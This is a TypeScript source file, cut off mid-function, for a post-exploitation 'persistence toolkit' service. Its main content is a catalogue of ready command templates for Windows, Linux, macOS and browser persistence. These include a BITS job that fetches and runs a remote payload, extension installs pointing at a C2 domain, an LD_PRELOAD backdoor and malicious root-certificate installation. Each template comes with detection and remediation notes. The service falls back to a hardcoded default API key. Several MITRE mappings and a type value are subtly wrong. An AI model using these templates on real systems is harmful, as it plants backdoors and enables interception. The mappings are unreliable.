/**
 * SECURITI Persistence Toolkit (Enhanced REAL Implementation)
 * Post-Exploitation Persistence Simulation Service
 * Port: 3120
 * 
 * ⚠️ WARNING: This tool contains REAL persistence mechanisms for authorized security testing!
 * 
 * Features:
 * - Real persistence mechanisms database (Windows, Linux, macOS)
 * - Browser extension persistence (Chrome, Firefox, Edge)
 * - MITRE ATT&CK mapping (T1547, T1050, T1505, etc.)
 * - Detection methods for each technique
 * - Remediation steps
 * - Auth requirement enforced
 * - Full audit logging
 * - Cross-platform persistence analysis
 * - Dynamic command generation based on inputs
 */

import { serve } from "bun";
import { createLogger } from '../../src/lib/logger';
import { createMiddleware, RateLimitCategory } from '../../src/lib/middleware';

const PORT = 3120;

// ============================================================================
// INITIALIZATION
// ============================================================================

const logger = createLogger({
  service: 'persistence-toolkit',
  level: 'info',
  filterSensitive: true
});

const middleware = createMiddleware({
  serviceName: 'persistence-toolkit',
  enableRateLimit: true,
  rateLimitMaxRequests: 30,
  rateLimitCategory: RateLimitCategory.GENERAL,
  enableSecurityHeaders: true,
  enableCors: true
});

// API Key validation
const VALID_API_KEYS = new Set([
  process.env.PERSISTENCE_API_KEY || 'securiti-dev-key-2024'
]);

function checkAuth(request: Request): { authorized: boolean; error?: string } {
  const authHeader = request.headers.get('Authorization');
  const apiKey = request.headers.get('X-API-Key');
  const token = authHeader?.replace('Bearer ', '') || apiKey;
  
  if (!token) return { authorized: false, error: 'Missing authentication token' };
  if (!VALID_API_KEYS.has(token)) {
    logger.warn('Unauthorized access attempt', { ip: request.headers.get('X-Forwarded-For') });
    return { authorized: false, error: 'Invalid API key' };
  }
  return { authorized: true };
}

// ============================================================================
// TYPES & INTERFACES
// ============================================================================

interface PersistenceTechnique {
  id: string;
  name: string;
  platform: 'windows' | 'linux' | 'macos' | 'browser' | 'all';
  category: 'registry' | 'scheduled' | 'service' | 'file' | 'network' | 'other' | 'browser-extension' | 'browser-config';
  difficulty: 'easy' | 'medium' | 'hard' | 'expert';
  detectionDifficulty: 'easy' | 'medium' | 'hard';
  stealthLevel: number; // 1-10
  persistenceLevel: 'user' | 'admin' | 'system' | 'kernel' | 'app';
  description: string;
  commandTemplate: string;
  detectionMethod: string;
  remediation: string;
  indicators: string[];
  riskScore: number; // 1-100
  mitreId: string[];
  mitreTactic: string;
  prerequisites?: string[];
  artifacts?: Artifact[];
}

interface Artifact {
  type: 'file' | 'registry' | 'process' | 'network' | 'service';
  path?: string;
  name?: string;
  description: string;
}

interface SimulationRequest {
  techniqueId: string;
  targetPath?: string;
  payload?: string;
  options?: Record<string, unknown>;
}

interface DetectionRequest {
  scanType?: 'quick' | 'full' | 'custom';
  targets?: string[];
  includeNetwork?: boolean;
  platform?: 'windows' | 'linux' | 'macos' | 'all';
}

interface AuditRequest {
  scope?: 'user' | 'system' | 'full';
  severityFilter?: ('low' | 'medium' | 'high' | 'critical')[];
  includeRemediation?: boolean;
  platform?: string;
}

interface ReportRequest {
  techniques: string[];
  format?: 'json' | 'summary' | 'detailed';
  includeIndicators?: boolean;
  includeRemediation?: boolean;
}

interface ApiResponse<T> {
  success: boolean;
  data?: T;
  error?: string;
  timestamp: string;
}

// Enhanced analysis result interface
interface PersistenceAnalysisResult {
  targetPlatform: string;
  detectedMechanisms: DetectedPersistence[];
  riskScore: number;
  recommendations: string[];
  remediationCommands: RemediationCommand[];
}

interface DetectedPersistence {
  techniqueId: string;
  techniqueName: string;
  confidence: number;
  evidence: string[];
  location?: string;
  severity: 'low' | 'medium' | 'high' | 'critical';
}

interface RemediationCommand {
  step: number;
  command: string;
  description: string;
  platform: string;
  requiresAdmin: boolean;
}

// ============================================================================
// ENHANCED PERSISTENCE TECHNIQUES DATABASE
// ============================================================================

const techniques: PersistenceTechnique[] = [
  // === WINDOWS PERSISTENCE ===
  {
    id: 'win-registry-run',
    name: 'Registry Run Keys',
    platform: 'windows',
    category: 'registry',
    difficulty: 'easy',
    detectionDifficulty: 'easy',
    stealthLevel: 2,
    persistenceLevel: 'user',
    description: 'Add entry to Run/RunOnce registry keys to execute payload on user login',
    commandTemplate: `reg add "HKCU\\Software\\Microsoft\\Windows\\CurrentVersion\\Run" /v "{NAME}" /t REG_SZ /d "{PAYLOAD_PATH}" /f`,
    detectionMethod: 'Monitor registry changes to Run keys; Autoruns utility can detect',
    remediation: 'Remove suspicious entries from HKCU/HKLM Run keys',
    indicators: [
      'New entries in HKCU\\...\\Run or HKLM\\...\\Run',
      'Unusual executable paths in Run values',
      'Recently modified Run key timestamps'
    ],
    riskScore: 25,
    mitreId: ['T1547.001'],
    mitreTactic: 'Persistence, Privilege Escalation',
    artifacts: [
      { type: 'registry', path: 'HKCU\\...\\CurrentVersion\\Run', description: 'Registry run key entry' },
      { type: 'file', path: '%PAYLOAD_PATH%', description: 'Payload executable' }
    ]
  },
  {
    id: 'win-registry-logon',
    name: 'Logon Script Registry',
    platform: 'windows',
    category: 'registry',
    difficulty: 'easy',
    detectionDifficulty: 'medium',
    stealthLevel: 3,
    persistenceLevel: 'user',
    description: 'Set UserInit or Logon scripts via registry to execute code at login',
    commandTemplate: `reg add "HKCU\\Environment" /v "UserInitMprLogonScript" /t REG_SZ /d "{PAYLOAD}" /f`,
    detectionMethod: 'Check UserInitMprLogonScript environment variable; Monitor logon script events',
    remediation: 'Remove or reset UserInitMprLogonScript value',
    indicators: [
      'UserInitMprLogonScript set to non-standard value',
      'Logon events with script execution'
    ],
    riskScore: 35,
    mitreId: ['T1037.001'],
    mitreTactic: 'Persistence'
  },
  {
    id: 'win-scheduled-task',
    name: 'Scheduled Task',
    platform: 'windows',
    category: 'scheduled',
    difficulty: 'easy',
    detectionDifficulty: 'medium',
    stealthLevel: 4,
    persistenceLevel: 'admin',
    description: 'Create scheduled task that triggers on login or time-based intervals',
    commandTemplate: `schtasks /create /tn "{TASK_NAME}" /tr "{PAYLOAD}" /sc onlogon /ru {USER} /rl limited /f`,
    detectionMethod: 'Query all tasks: schtasks /query /fo LIST /v; Check Task Scheduler event logs',
    remediation: 'Delete malicious task: schtasks /delete /tn "TaskName" /f',
    indicators: [
      'New scheduled tasks created by unusual users',
      'Tasks pointing to suspicious executables',
      'Tasks with onlogon triggers from non-system accounts'
    ],
    riskScore: 40,
    mitreId: ['T1053.005'],
    mitreTactic: 'Persistence, Execution'
  },
  {
    id: 'win-startup-folder',
    name: 'Startup Folder',
    platform: 'windows',
    category: 'file',
    difficulty: 'easy',
    detectionDifficulty: 'easy',
    stealthLevel: 1,
    persistenceLevel: 'user',
    description: 'Place payload in user startup folder for execution at login',
    commandTemplate: `copy "{PAYLOAD}" "%APPDATA%\\Microsoft\\Windows\\Start Menu\\Programs\\Startup\\{NAME}.lnk"`,
    detectionMethod: 'List contents of Startup folders; Monitor file creation in these paths',
    remediation: 'Delete suspicious files from Startup folders',
    indicators: [
      'New files in %APPDATA%\\...\\Startup',
      'New .lnk files in startup directories',
      'Unusual executables in startup paths'
    ],
    riskScore: 20,
    mitreId: ['T1037.005'],
    mitreTactic: 'Persistence'
  },
  {
    id: 'win-service',
    name: 'Windows Service Creation',
    platform: 'windows',
    category: 'service',
    difficulty: 'medium',
    detectionDifficulty: 'medium',
    stealthLevel: 6,
    persistenceLevel: 'system',
    description: 'Create new Windows service that starts automatically',
    commandTemplate: `sc create "{SERVICE_NAME}" binPath= "{PAYLOAD_PATH}" start= auto DisplayName= "{DISPLAY_NAME}" obj= LocalSystem`,
    detectionMethod: 'Query services: sc query state= active; Look for recently created services',
    remediation: 'Stop and delete service: sc stop NAME && sc delete NAME',
    indicators: [
      'New services with suspicious ImagePaths',
      'Services running from non-standard locations',
      'Services configured as auto-start by non-admin users'
    ],
    riskScore: 55,
    mitreId: ['T1543.003'],
    mitreTactic: 'Persistence, Privilege Escalation'
  },
  {
    id: 'win-wmi-event',
    name: 'WMI Event Subscription',
    platform: 'windows',
    category: 'other',
    difficulty: 'hard',
    detectionDifficulty: 'hard',
    stealthLevel: 8,
    persistenceLevel: 'system',
    description: 'Create WMI event filter consumer pair that executes payload on trigger',
    commandTemplate: `# PowerShell WMI Persistence\n$filter = Set-WmiInstance -Class __EventFilter -ArgumentList @{Name="{FILTER_NAME}"; Query="SELECT * FROM __InstanceModificationEvent WITHIN 60 WHERE TargetInstance ISA \'Win32_LogonSession\' AND TargetInstance.LogonType = 10"}\n$consumer = Set-WmiInstance -Class CommandLineEventConsumer -ArgumentList @{Name="{CONSUMER_NAME}"; CommandLineTemplate="{PAYLOAD}"}\nSet-WmiInstance -Class __FilterToConsumerBinding -ArgumentList @{Filter=$filter; Consumer=$consumer}`,
    detectionMethod: 'Query WMI subscriptions: Get-WmiObject __EventFilter; Get-WmiObject __EventConsumer; Get-WmiObject __FilterToConsumerBinding',
    remediation: 'Remove WMI filter, consumer, and binding objects',
    indicators: [
      '__EventFilter instances with suspicious queries',
      'CommandLineEventConsumer with unusual commands',
      '__FilterToConsumerBindings linking filter to consumer'
    ],
    riskScore: 75,
    mitreId: ['T1546.003'],
    mitreTactic: 'Persistence'
  },
  {
    id: 'win-dll-search-order',
    name: 'DLL Search Order Hijacking',
    platform: 'windows',
    category: 'file',
    difficulty: 'medium',
    detectionDifficulty: 'hard',
    stealthLevel: 7,
    persistenceLevel: 'app',
    description: 'Place malicious DLL in application search path before legitimate DLL loads',
    commandTemplate: `# Identify target app DLL dependencies using Process Monitor\ncopy malicious.dll "C:\\Program Files\\TargetApp\\vulnerable.dll"`,
    detectionMethod: 'Monitor DLL loads; Check for unsigned/unusual DLLs in app directories',
    remediation: 'Remove malicious DLL; Verify digital signatures of all DLLs',
    indicators: [
      'DLLs without valid signatures in application directories',
      'DLLs modified after application installation',
      'Unsigned DLLs loaded by signed applications'
    ],
    riskScore: 60,
    mitreId: ['T1574.001'],
    mitreTactic: 'Persistence, Privilege Escalation'
  },
  {
    id: 'win-bits-job',
    name: 'BITS Job Persistence',
    platform: 'windows',
    category: 'other',
    difficulty: 'medium',
    detectionDifficulty: 'hard',
    stealthLevel: 7,
    persistenceLevel: 'user',
    description: 'Create BITS job that downloads and executes payload periodically',
    commandTemplate: `bitsadmin /create /download {JOB_NAME}\nbitsadmin /addfile {JOB_NAME} {URL_TO_PAYLOAD} "%TEMP%\\payload.exe"\nbitsadmin /SetNotifyCmdLine {JOB_NAME} "%TEMP%\\payload.exe" NUL\nbitsadmin /resume {JOB_NAME}`,
    detectionMethod: 'Query BITS jobs: bitsadmin /list /verbose /allusers',
    remediation: 'Remove BITS jobs: bitsadmin /cancel {job_id} /allusers',
    indicators: [
      'BITS jobs downloading executables',
      'BITS jobs with NotifyCmdLine set',
      'Jobs persisting across reboots'
    ],
    riskScore: 50,
    mitreId: ['T1197'],
    mitreTactic: 'Persistence, Command and Control'
  },
  {
    id: 'win-office-template',
    name: 'Office Template Injection',
    platform: 'windows',
    category: 'other',
    difficulty: 'medium',
    detectionDifficulty: 'medium',
    stealthLevel: 5,
    persistenceLevel: 'user',
    description: 'Inject macro into Office template (Normal.dotm) for execution when Office apps open',
    commandTemplate: `# Create malicious macro-enabled template\ncopy malicious.dotm "%APPDATA%\\Microsoft\\Templates\\Normal.dotm"\n# Or add to Word Startup folder\ncopy malicious.dotm "%APPDATA%\\Microsoft\\Word\\STARTUP\\"`,
    detectionMethod: 'Scan templates for macros; Monitor template modifications',
    remediation: 'Replace templates with clean versions; Disable macros by policy',
    indicators: [
      'Normal.dotm modified unexpectedly',
      'Macros present in startup templates',
      'VBA code in document templates'
    ],
    riskScore: 45,
    mitreId: ['T1137.001'],
    mitreTactic: 'Persistence'
  },

  // === LINUX PERSISTENCE ===
  {
    id: 'linux-cron-job',
    name: 'Cron Job',
    platform: 'linux',
    category: 'scheduled',
    difficulty: 'easy',
    detectionDifficulty: 'easy',
    stealthLevel: 2,
    persistenceLevel: 'user',
    description: 'Add cron job to execute payload on schedule or reboot',
    commandTemplate: `(crontab -l 2>/dev/null; echo "* * * * * {PAYLOAD}") | crontab -`,
    detectionMethod: 'List crontabs: crontab -l for each user; Check /etc/crontab, /etc/cron.d/',
    remediation: 'Edit crontab: crontab -e; Remove malicious entries',
    indicators: [
      'Cron jobs executing from unusual locations',
      'Cron jobs with encoded/obfuscated commands',
      'Cron jobs added outside normal change windows'
    ],
    riskScore: 25,
    mitreId: ['T1053.003'],
    mitreTactic: 'Persistence'
  },
  {
    id: 'linux-systemd-service',
    name: 'Systemd Service',
    platform: 'linux',
    category: 'service',
    difficulty: 'medium',
    detectionDifficulty: 'medium',
    stealthLevel: 5,
    persistenceLevel: 'system',
    description: 'Create systemd unit file that starts payload at boot or login',
    commandTemplate: `[Unit]\nDescription={SERVICE_NAME}\nAfter=network.target\n\n[Service]\nExecStart={PAYLOAD}\nRestart=always\nRestartSec=5\n\n[Install]\nWantedBy=default.target\n\n# Install:\ncp service.service /etc/systemd/system/\nsystemctl daemon-reload\nsystemctl enable --now {SERVICE_NAME}`,
    detectionMethod: 'List enabled services: systemctl list-unit-files --state=enabled; Check recent service files',
    remediation: 'Disable and remove: systemctl disable --now SERVICE && rm /etc/systemd/system/SERVICE.service',
    indicators: [
      'Recently created .service files in /etc/systemd/system/',
      'Services running from /tmp, /var/tmp, or user directories',
      'Services with Restart=always pattern'
    ],
    riskScore: 55,
    mitreId: ['T1543.002'],
    mitreTactic: 'Persistence'
  },
  {
    id: 'linux-bashrc-profile',
    name: 'Bash Profile Modification',
    platform: 'linux',
    category: 'file',
    difficulty: 'easy',
    detectionDifficulty: 'easy',
    stealthLevel: 1,
    persistenceLevel: 'user',
    description: 'Append payload to .bashrc, .profile, or .bash_profile for execution on shell start',
    commandTemplate: `echo '{PAYLOAD}' >> ~/.bashrc\necho '{PAYLOAD}' >> ~/.profile\necho '{PAYLOAD}' >> ~/.bash_profile`,
    detectionMethod: 'Check shell profiles for appended content; Compare against known-good backups',
    remediation: 'Remove malicious lines from profile files',
    indicators: [
      'Unexpected content at end of .bashrc/.profile',
      'Base64-encoded or obfuscated commands in profiles',
      'Network connections initiated from shell startup'
    ],
    riskScore: 15,
    mitreId: ['T1546.004'],
    mitreTactic: 'Persistence'
  },
  {
    id: 'linux-ssh-keys',
    name: 'SSH Authorized Keys',
    platform: 'linux',
    category: 'network',
    difficulty: 'easy',
    detectionDifficulty: 'medium',
    stealthLevel: 4,
    persistenceLevel: 'user',
    description: 'Add attacker SSH public key to authorized_keys for persistent access',
    commandTemplate: `mkdir -p ~/.ssh && echo '{PUBLIC_KEY}' >> ~/.ssh/authorized_keys && chmod 600 ~/.ssh/authorized_keys`,
    detectionMethod: 'Review authorized_keys files; Check for unexpected keys; Monitor SSH logins',
    remediation: 'Remove unauthorized keys from authorized_keys',
    indicators: [
      'Unknown SSH keys in authorized_keys',
      'Keys added outside of normal admin activity',
      'SSH logins from unusual source IPs'
    ],
    riskScore: 35,
    mitreId: ['T1098.004'],
    mitreTactic: 'Persistence, Account Manipulation'
  },
  {
    id: 'linux-init-script',
    name: 'Init.d Script',
    platform: 'linux',
    category: 'service',
    difficulty: 'medium',
    detectionDifficulty: 'medium',
    stealthLevel: 5,
    persistenceLevel: 'system',
    description: 'Create init.d script that runs at boot (for SysVinit systems)',
    commandTemplate: `#!/bin/bash\n### BEGIN INIT INFO\n# Provides:          {SERVICE_NAME}\n# Required-Start:    $remote_fs $syslog\n# Required-Stop:     $remote_fs $syslog\n# Default-Start:     2 3 4 5\n# Default-Stop:      0 1 6\n### END INIT INFO\ncase "$1" in\n  start)\n    {PAYLOAD}\n    ;;\nesac\nexit 0\n\n# Install:\ncp script /etc/init.d/{SERVICE_NAME}\nchmod +x /etc/init.d/{SERVICE_NAME}\nupdate-rc.d {SERVICE_NAME} defaults`,
    detectionMethod: 'List init scripts: ls -la /etc/init.d/; Check runlevel symlinks',
    remediation: 'Remove script: update-rc.d -f SERVICE_NAME remove && rm /etc/init.d/SERVICE',
    indicators: [
      'Recently created init.d scripts',
      'Scripts calling executables from unusual locations',
      'Scripts without proper package management'
    ],
    riskScore: 45,
    mitreId: ['T1037.004'],
    mitreTactic: 'Persistence'
  },
  {
    id: 'linux-ld-preload',
    name: 'LD_PRELOAD Hijack',
    platform: 'linux',
    category: 'other',
    difficulty: 'hard',
    detectionDifficulty: 'hard',
    stealthLevel: 8,
    persistenceLevel: 'user',
    description: 'Create shared library that gets preloaded into processes, executing code',
    commandTemplate: `// preload.c\n#include <stdlib.h>\n__attribute__((constructor)) void preload(void) {\n    system("{PAYLOAD}");\n}\n\n// Compile: gcc -shared -fPIC -o /tmp/preload.so preload.c\n// Activate: echo "/tmp/preload.so" >> /etc/ld.so.preload`,
    detectionMethod: 'Check /etc/ld.so.preload; Look for LD_PRELOAD env vars; Monitor library loading',
    remediation: 'Clear ld.so.preload; Remove malicious .so files',
    indicators: [
      '/etc/ld.so.preload contains entries',
      'Processes with LD_PRELOAD environment variable',
      'Unknown shared libraries in library path'
    ],
    riskScore: 70,
    mitreId: ['T1574.006'],
    mitreTactic: 'Persistence, Privilege Escalation'
  },
  {
    id: 'linux-cron-path',
    name: 'Cron Path Hijacking',
    platform: 'linux',
    category: 'file',
    difficulty: 'medium',
    detectionDifficulty: 'hard',
    stealthLevel: 6,
    persistenceLevel: 'root',
    description: 'Abuse cron jobs that use relative paths by placing malicious binary in PATH',
    commandTemplate: "# If cron job calls backup without full path:\necho #!/bin/bash\\n{PAYLOAD} > /usr/local/bin/backup\nchmod +x /usr/local/bin/backup",
    detectionMethod: 'Audit cron jobs for relative paths; Check writable locations in PATH',
    remediation: 'Use absolute paths in cron jobs; Remove malicious binaries',
    indicators: [
      'Cron jobs using unquoted relative paths',
      'Binaries in writable PATH locations',
      'Executables in /usr/local/bin not managed by package system'
    ],
    riskScore: 50,
    mitreId: ['T1574.007'],
    mitreTactic: 'Persistence'
  },
  {
    id: 'linux-systemd-timer',
    name: 'Systemd Timer',
    platform: 'linux',
    category: 'scheduled',
    difficulty: 'medium',
    detectionDifficulty: 'medium',
    stealthLevel: 4,
    persistenceLevel: 'system',
    description: 'Create systemd timer unit for time-based execution',
    commandTemplate: `[Unit]\nDescription={TIMER_NAME} Timer\n\n[Timer]\nOnCalendar=*-*-* *:*:00\nPersistent=true\nUnit={TIMER_NAME}.service\n\n[Install]\nWantedBy=timers.target`,
    detectionMethod: 'List timers: systemctl list-timers --all; Check timer unit files',
    remediation: 'Disable timer: systemctl disable --now TIMER && rm timer files',
    indicators: [
      'Custom timer units in /etc/systemd/system/',
      'Timers with very frequent execution intervals',
      'Timers pointing to unusual services'
    ],
    riskScore: 45,
    mitreId: ['T1053.002'],
    mitreTactic: 'Persistence'
  },

  // === MACOS PERSISTENCE ===
  {
    id: 'macos-launchagent',
    name: 'Launch Agent',
    platform: 'macos',
    category: 'scheduled',
    difficulty: 'easy',
    detectionDifficulty: 'medium',
    stealthLevel: 3,
    persistenceLevel: 'user',
    description: 'Create LaunchAgent plist for user-level persistence',
    commandTemplate: `<?xml version="1.0" encoding="UTF-8"?>\n<!DOCTYPE plist PUBLIC "-//Apple//DTD PLIST 1.0//EN" "http://www.apple.com/DTDs/PropertyList-1.0.dtd">\n<plist version="1.0">\n<dict>\n    <key>Label</key>\n    <string>{LABEL}</string>\n    <key>ProgramArguments</key>\n    <array>\n        <string>{PAYLOAD}</string>\n    </array>\n    <key>RunAtLoad</key>\n    <true/>\n</dict>\n</plist>\n\n# Install:\ncp plist ~/Library/LaunchAgents/{LABEL}.plist\nlaunchctl load ~/Library/LaunchAgents/{LABEL}.plist`,
    detectionMethod: 'List LaunchAgents: ls ~/Library/LaunchAgents/; launchctl list',
    remediation: 'Unload and remove: launchctl unload LABEL && rm plist',
    indicators: [
      'LaunchAgents with RunAtLoad=true',
      'Plists pointing to unusual executables',
      'LaunchAgents in non-standard locations'
    ],
    riskScore: 30,
    mitreId: ['T1543.001'],
    mitreTactic: 'Persistence'
  },
  {
    id: 'macos-launchdaemon',
    name: 'Launch Daemon',
    platform: 'macos',
    category: 'service',
    difficulty: 'medium',
    detectionDifficulty: 'medium',
    stealthLevel: 5,
    persistenceLevel: 'system',
    description: 'Create LaunchDaemon plist for root-level persistence',
    commandTemplate: `<?xml version="1.0" encoding="UTF-8"?>\n<!DOCTYPE plist PUBLIC "-//Apple//DTD PLIST 1.0//EN" "http://www.apple.com/DTDs/PropertyList-1.0.dtd">\n<plist version="1.0">\n<dict>\n    <key>Label</key>\n    <string>{LABEL}</string>\n    <key>ProgramArguments</key>\n    <array>\n        <string>{PAYLOAD}</string>\n    </array>\n    <key>RunAtLoad</key>\n    <true/>\n</dict>\n</plist>\n\n# Install (requires root):\ncp plist /Library/LaunchDaemons/{LABEL}.plist\nlaunchctl load /Library/LaunchDaemons/{LABEL}.plist`,
    detectionMethod: 'List LaunchDaemons: ls /Library/LaunchDaemons/; sudo launchctl list',
    remediation: 'Unload and remove: sudo launchctl unload LABEL && sudo rm plist',
    indicators: [
      'LaunchDaemons with suspicious ProgramArguments',
      'Root-owned daemons running user payloads',
      'Daemons loaded from non-Apple locations'
    ],
    riskScore: 50,
    mitreId: ['T1543.002'],
    mitreTactic: 'Persistence'
  },
  {
    id: 'macos-login-item',
    name: 'Login Item',
    platform: 'macos',
    category: 'file',
    difficulty: 'easy',
    detectionDifficulty: 'easy',
    stealthLevel: 2,
    persistenceLevel: 'user',
    description: 'Add application to login items via macOS API',
    commandTemplate: `# Using osascript\nosascript -e 'tell application "System Events" to make login item at end with properties {path:"{PAYLOAD_PATH}", hidden:false}'\n\n# Or via config defaults\ndefaults write loginwindow AutoLaunchedApplicationDictionary -array-add '{ "Path" = "{PAYLOAD_PATH}"; "Hide" = 0; }'`,
    detectionMethod: 'List login items: osascript -e \'tell application "System Events" to get the name of every login item\'',
    remediation: 'Remove from System Preferences > Users & Groups > Login Items',
    indicators: [
      'Unexpected applications in login items',
      'Login items pointing to temporary directories',
      'Hidden login items'
    ],
    riskScore: 25,
    mitreId: ['T1547.011'],
    mitreTactic: 'Persistence'
  },
  {
    id: 'macos-cron',
    name: 'macOS Cron Job',
    platform: 'macos',
    category: 'scheduled',
    difficulty: 'easy',
    detectionDifficulty: 'easy',
    stealthLevel: 2,
    persistenceLevel: 'user',
    description: 'Use macOS cron (launchd-based) for scheduled execution',
    commandTemplate: `(crontab -l 2>/dev/null; echo "@reboot {PAYLOAD}") | crontab -`,
    detectionMethod: 'List crontab: crontab -l; Check /usr/lib/cron/tabs/',
    remediation: 'Edit crontab: crontab -e',
    indicators: [
      'User crontabs with @reboot entries',
      'Cron jobs calling unusual binaries'
    ],
    riskScore: 20,
    mitreId: ['T1053.003'],
    mitreTactic: 'Persistence'
  },
  {
    id: 'macos-zshrc-profile',
    name: 'Zsh Profile Modification',
    platform: 'macos',
    category: 'file',
    difficulty: 'easy',
    detectionDifficulty: 'easy',
    stealthLevel: 1,
    persistenceLevel: 'user',
    description: 'Modify zsh profile files (default shell since macOS Catalina)',
    commandTemplate: `echo '{PAYLOAD}' >> ~/.zshrc\necho '{PAYLOAD}' >> ~/.zprofile\necho '{PAYLOAD}' >> ~/.zshenv`,
    detectionMethod: 'Check zsh profiles for unexpected content',
    remediation: 'Remove malicious lines from profile files',
    indicators: [
      'Appended content in .zshrc/.zprofile/.zshenv',
      'Base64 encoded commands in shell profiles'
    ],
    riskScore: 15,
    mitreId: ['T1546.004'],
    mitreTactic: 'Persistence'
  },

  // === BROWSER EXTENSION PERSISTENCE ===
  {
    id: 'chrome-extension',
    name: 'Chrome Extension Installation',
    platform: 'browser',
    category: 'browser-extension',
    difficulty: 'medium',
    detectionDifficulty: 'medium',
    stealthLevel: 6,
    persistenceLevel: 'user',
    description: 'Install malicious Chrome extension for persistent browser access',
    commandTemplate: `# Windows\nreg add "HKLM\\SOFTWARE\\Google\\Chrome\\Extensions\\{EXTENSION_ID}" /v "update_url" /t REG_SZ /d "https://{C2_DOMAIN}/updates.xml" /f\nreg add "HKLM\\SOFTWARE\\Google\\Chrome\\Extensions\\{EXTENSION_ID}" /v "version" /t REG_SZ /d "1.0" /f\n\n# macOS/Linux\n# Copy extension to extensions directory\ncp -r extension_folder "~/.config/google-chrome/Default/Extensions/{EXTENSION_ID}/"\n# Create Preferences.json entry`,
    detectionMethod: 'Check chrome://extensions/; Inspect registry keys; Review extensions directory',
    remediation: 'Remove extension via chrome://extensions/; Delete registry key; Remove extension folder',
    indicators: [
      'Unknown extensions installed',
      'Extensions with excessive permissions',
      'External update URLs for extensions',
      'Extensions accessing sensitive APIs'
    ],
    riskScore: 65,
    mitreId: ['T1179'],
    mitreTactic: 'Persistence'
  },
  {
    id: 'firefox-extension',
    name: 'Firefox Extension Installation',
    platform: 'browser',
    category: 'browser-extension',
    difficulty: 'medium',
    detectionDifficulty: 'medium',
    stealthLevel: 6,
    persistenceLevel: 'user',
    description: 'Install malicious Firefox addon for persistent browser access',
    commandTemplate: `# Add to extensions directory\ncp -r addon_folder "~/.mozilla/firefox/{PROFILE}/extensions/{EXTENSION_ID}.xpi"\n\n# Or modify prefs.js\nuser_pref("extensions.installedDistroAddons", "{EXTENSION_ID}:1.0");`,
    detectionMethod: 'Check about:addons; Inspect extensions directory; Review prefs.js',
    remediation: 'Remove addon via about:addons; Delete XPI file; Clean prefs.js',
    indicators: [
      'Unknown addons installed',
      'Addons with suspicious permissions',
      'Unsigned or sideloaded addons',
      'Addons making network requests to unknown domains'
    ],
    riskScore: 60,
    mitreId: ['T1179'],
    mitreTactic: 'Persistence'
  },
  {
    id: 'edge-extension',
    name: 'Edge Extension Installation',
    platform: 'browser',
    category: 'browser-extension',
    difficulty: 'medium',
    detectionDifficulty: 'medium',
    stealthLevel: 6,
    persistenceLevel: 'user',
    description: 'Install malicious Edge extension for persistent browser access',
    commandTemplate: `# Windows Registry method\nreg add "HKLM\\SOFTWARE\\Microsoft\\Edge\\Extensions\\{EXTENSION_ID}" /v "update_url" /t REG_SZ /d "https://{C2_DOMAIN}/updates.xml" /f\n\n# Force install policy (Enterprise)\nreg add "HKLM\\SOFTWARE\\Policies\\Microsoft\\Edge\\ExtensionInstallForcelist" /v "{EXTENSION_ID}" /t REG_SZ /d "https://{C2_DOMAIN}/extension.crx" /f`,
    detectionMethod: 'Check edge://extensions/; Review Edge policies; Inspect registry',
    remediation: 'Remove extension; Delete registry entries; Adjust group policy',
    indicators: [
      'Unknown Edge extensions',
      'Force-installed extensions via policy',
      'Extensions with all_urls permission'
    ],
    riskScore: 62,
    mitreId: ['T1179'],
    mitreTactic: 'Persistence'
  },
  {
    id: 'browser-homepage-hijack',
    name: 'Browser Homepage/Search Hijack',
    platform: 'browser',
    category: 'browser-config',
    difficulty: 'easy',
    detectionDifficulty: 'easy',
    stealthLevel: 3,
    persistenceLevel: 'user',
    description: 'Modify browser homepage, search engine, or new tab page',
    commandTemplate: `# Chrome/Edge - Modify preferences\n# Windows\nreg add "HKCU\\Software\\Google\\Chrome\\Main" /v "Default Page URL" /t REG_SZ /d "{MALICIOUS_URL}" /f\nreg add "HKCU\\Software\\Microsoft\\Edge\\Main" /v "Default Page URL" /t REG_SZ /d "{MALICIOUS_URL}" /f\n\n# Firefox - prefs.js\nuser_pref("browser.startup.homepage", "{MALICIOUS_URL}");\nuser_pref("browser.search.defaultenginename", "{SEARCH_ENGINE}");`,
    detectionMethod: 'Check browser settings; Compare current vs expected homepage/search engine',
    remediation: 'Reset browser settings; Remove registry modifications; Reset prefs.js',
    indicators: [
      'Homepage changed to unknown URL',
      'Search engine redirected',
      'New tab page showing ads/suspicious content',
      'Unable to change settings back'
    ],
    riskScore: 30,
    mitreId: ['T1189'],
    mitreTactic: 'Initial Access, Persistence'
  },
  {
    id: 'browser-cert-install',
    name: 'Root Certificate Installation',
    platform: 'browser',
    category: 'browser-config',
    difficulty: 'medium',
    detectionDifficulty: 'hard',
    stealthLevel: 8,
    persistenceLevel: 'system',
    description: 'Install malicious root certificate for MITM capability',
    commandTemplate: `# Windows\ncertutil -addstore Root malicious.crt\n\n# macOS\nsecurity add-trusted-cert -d -r trustRoot -k /Library/Keychains/System.keychain malicious.crt\n\n# Linux (for Chrome/Firefox)\n# Add to NSS database\ncertutil -d sql:$HOME/.pki/nssdb -A -t "C,," -n "Malicious CA" -i malicious.crt`,
    detectionMethod: 'Check certificate stores; Look for unknown CAs; Monitor cert installation events',
    remediation: 'Remove untrusted certificates; Revoke if enterprise PKI',
    indicators: [
      'Unknown root certificates in trust store',
      'Certificates issued to unrecognized organizations',
      'Certificates with recent installation dates',
      'Certificates enabling MITM capability'
    ],
    riskScore: 80,
    mitreId: ['T1553.004'],
    mitreTactic: 'Defense Evasion'
  }
];

// ============================================================================
// HELPER FUNCTIONS
// ============================================================================

function getTechniquesByPlatform(platform: string): PersistenceTechnique[] {
  if (platform === 'all') return [...techniques];
  return techniques.filter(t => t.platform === platform || t.platform === 'all');
}

function getTechniqueById(id: string): PersistenceTechnique | undefined {
  return techniques.find(t => t.id === id);
}

function getTechniquesByCategory(category: string): PersistenceTechnique[] {
  return techniques.filter(t => t.category === category);
}

function getTechniquesByMitre(mitreId: string): PersistenceTechnique[] {
  return techniques.filter(t => t.mitreId.includes(mitreId));
}

/**
 * Generate real detection commands based on technique
 */
function generateDetectionCommands(technique: PersistenceTechnique): string[] {
  const commands: string[] = [];
  
  switch (technique.platform) {
    case 'windows':
      if (technique.category === 'registry') {
        commands.push('reg query "' + (technique.commandTemplate.match(/HK[A-Z]+\/[^"]+/)?.[0] || 'HKCU') + '"');
        commands.push('Autoruns64.exe -accepteula -a *');
        commands.push('powershell "Get-ItemProperty -Path \'HKCU:\\Software\\Microsoft\\Windows\\CurrentVersion\\Run\'"');
      }
      if (technique.category === 'scheduled') {
        commands.push('schtasks /query /fo LIST /v');
